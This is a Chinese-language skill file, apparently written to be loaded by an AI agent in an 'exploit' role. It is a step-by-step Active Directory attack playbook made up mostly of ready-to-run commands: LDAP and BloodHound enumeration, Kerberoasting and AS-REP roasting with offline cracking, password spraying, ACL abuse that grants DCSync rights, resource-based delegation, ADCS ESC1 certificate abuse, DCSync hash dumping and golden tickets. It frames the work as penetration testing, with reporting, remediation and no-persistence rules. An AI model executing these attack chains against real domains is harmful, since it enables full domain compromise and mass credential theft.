---
name: ad-attack
description: Active Directory 攻击：域内信息收集、Kerberoasting、AS-REP Roasting、密码喷洒、ACL 滥用、委派、ADCS 证书攻击、DCSync
whenToUse: 拿到域内普通账号口令或机器账号，需要从"有个账号"打到域控
role: exploit
enabled: true
---

# Active Directory 攻击

## 0 · 前置

**没有域账号就打不了 AD 的核心链路**（Kerberoasting 之外都需要能查 LDAP）。所以顺序是：

```
拿到任意域账号 → 枚举 → 找可 Kerberoast 的服务账号 → 破解 → 提权 → DCSync
```

```bash
# 确认是域环境
nltest /dsgetdc:DOMAIN 2>/dev/null
echo $USERDNSDOMAIN
# Linux 侧
ldapsearch -x -H ldap://DC_IP -b "dc=corp,dc=local" -s base
```

---

## 1 · 枚举

**BloodHound**（图形化找攻击路径，最省时间）：

```bash
# Linux 采集
bloodhound-python -u USER -p PASS -d corp.local -ns DC_IP -c All
# 产出 zip 后在 BloodHound 里看 "Shortest Paths to Domain Admins"
```

**ldapsearch 手工枚举**：

```bash
# 域管
ldapsearch -x -H ldap://DC -D "USER@corp.local" -w PASS \
  -b "dc=corp,dc=local" "(memberOf=cn=Domain Admins,cn=Users,dc=corp,dc=local)" sAMAccountName

# 有 SPN 的账号（Kerberoastable）
ldapsearch -x -H ldap://DC -D "USER@corp.local" -w PASS \
  -b "dc=corp,dc=local" "(&(objectClass=user)(servicePrincipalName=*))" sAMAccountName servicePrincipalName

# 不用预认证的账号（AS-REP roastable）
ldapsearch -x -H ldap://DC -D "USER@corp.local" -w PASS \
  -b "dc=corp,dc=local" "(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))" sAMAccountName
```

`4194304` = `DONT_REQ_PREAUTH`，这几个账号最容易拿。

---

## 2 · Kerberoasting

请求服务票据，离线爆破票据里的密码哈希 —— **不需要管理员权限，只需要任意域账号**。

```bash
# Impacket
GetUserSPNs.py corp.local/USER:PASS -dc-ip DC_IP -request -outputfile kerb.txt

# 破解
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt

# 或 john
john --format=krb5tgs kerb.txt --wordlist=rockyou.txt
```

**命中率取决于服务账号密码强度**。老系统里服务账号常年不换密码，命中率不低。

---

## 3 · AS-REP Roasting

针对 `DONT_REQ_PREAUTH` 的账号，**连口令都不需要**就能拿到可爆破的哈希：

```bash
GetNPUsers.py corp.local/ -dc-ip DC_IP -usersfile users.txt -format hashcat -outputfile asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt
```

**这一步在"没有任何凭据"时也能做**——只要能连到 DC 且知道用户名列表。

---

## 4 · 密码喷洒

**不要用爆破**（会锁账号）。喷洒是"一个弱口令试所有账号"，每个账号只试一次：

```bash
# 先查锁定策略！这一步不能省
net accounts /domain
# 或
rpcclient -U USER%PASS DC_IP -c "getdompwinfo"

#  spraying
crackmapexec smb DC_IP -u users.txt -p 'Summer2026!' --continue-on-success
```

**铁律**：`lockoutThreshold` 为 3 时，同一账号 30 分钟内最多试 2 次。**先看策略再喷**，锁了域管账号这事没法收场。

---

## 5 · ACL 滥用

BloodHound 里能看到 `GenericAll`、`WriteDACL`、`ForceChangePassword` 这类边。三条最常用：

```bash
# ForceChangePassword：直接改别人密码
net rpc password TARGET_USER -U USER%PASS -S DC_IP

# GenericAll on user：改密码或加 SPN 后 Kerberoast
Set-ADUser -Identity TARGET -Add @{servicePrincipalName='fake/svc'}

# WriteDACL：给自己加 DCSync 权限
Add-DomainObjectAcl -TargetIdentity "DC=corp,DC=local" -PrincipalIdentity USER -Rights DCSync
```

Linux 侧对应 `bloodyAD`：

```bash
bloodyAD -u USER -p PASS -d corp.local --host DC_IP add dcsync USER
```

---

## 6 · 委派

| 类型 | 特征 | 打法 |
|---|---|---|
| **非约束委派** | 账号属性 `TRUSTED_FOR_DELEGATION` | 诱导域管连到自己的机器，抓 TGT |
| **约束委派** | `msDS-AllowedToDelegateTo` | 用 S4U2Self+S4U2Proxy 伪造任意用户访问指定服务 |
| **基于资源的约束委派（RBCD）** | 目标机器对象的 `msDS-AllowedToActOnBehalfOfOtherIdentity` | 有 `GenericWrite` 就能配，然后 S4U 打目标 |

**RBCD 最实用**（不需要域管）：

```bash
# 1) 建一个机器账号（有 MachineAccountQuota 时，默认 10）
addcomputer.py corp.local/USER:PASS -computer-name FAKE\$ -computer-pass 'Pass123!' -dc-ip DC_IP

# 2) 配置目标允许 FAKE$ 委派
rbcd.py -delegate-from 'FAKE$' -delegate-to 'TARGET$' -action write corp.local/USER:PASS -dc-ip DC_IP

# 3) S4U 拿目标机器上管理员的服务票据
getST.py -spn cifs/TARGET.corp.local corp.local/'FAKE$':'Pass123!' -impersonate Administrator -dc-ip DC_IP
export KRB5CCNAME=Administrator.ccache
secretsdump.py -k -no-pass TARGET.corp.local
```

---

## 7 · ADCS（证书服务）

ADCS 配错能直接拿域管，且**不需要打任何机器**。

```bash
# 枚举模板与漏洞
certipy find -u USER@corp.local -p PASS -dc-ip DC_IP -vulnerable
```

**ESC1（最常见）**：模板允许请求者指定 SAN + 低权限可注册 → 直接请求一张"域管"证书：

```bash
certipy req -u USER@corp.local -p PASS -ca CA_NAME -template VULN_TEMPLATE \
  -upn administrator@corp.local -dc-ip DC_IP

# 用证书换 TGT
certipy auth -pfx administrator.pfx -dc-ip DC_IP
```

其他：ESC4（模板 ACL 可控）、ESC6（`EDITF_ATTRIBUTESUBJECTALTNAME2` 全局开）、ESC8（HTTP 端点 + 中继）。

---

## 8 · DCSync（终点）

拿到 `Replicating Directory Changes` 权限后，**不用登录域控**就能导出全部哈希：

```bash
secretsdump.py corp.local/USER:PASS@DC_IP -just-dc-ntlm

# 或 mimikatz
lsadump::dcsync /domain:corp.local /user:krbtgt
```

拿到 `krbtgt` 哈希 → 可造黄金票据（`kerberos::golden`），**这是域内最高权限**，也意味着对方必须双次重置 krbtgt 才能恢复。

---

## 9 · 交付

1. **攻击链**：起点（哪个普通账号）→ 每一跳用了什么边 → 终点（域管/DCSync）。
2. **证据**：`whoami /groups` 在域控上的输出、或 `secretsdump` 的哈希列表（**打码**）。
3. **影响**：普通域用户 → 域管，这中间的差距就是报告的核心结论。
4. **修复**：服务账号改强口令、清理 SPN、收 ACL、关不必要的委派、修 ADCS 模板、krbtgt 双次重置。

## 铁律

- **先查锁定策略再喷密码**，锁了域管账号是事故。
- **Kerberoast / AS-REP 是离线爆破**，不要在线试，没有锁定风险。
- **DCSync 之后对方必须重置 krbtgt 两次**，报告里要明确写，否则修复不完整。
- **别在域控上留东西**：黄金票据、计划任务这类持久化，除非明确要求，否则不做。
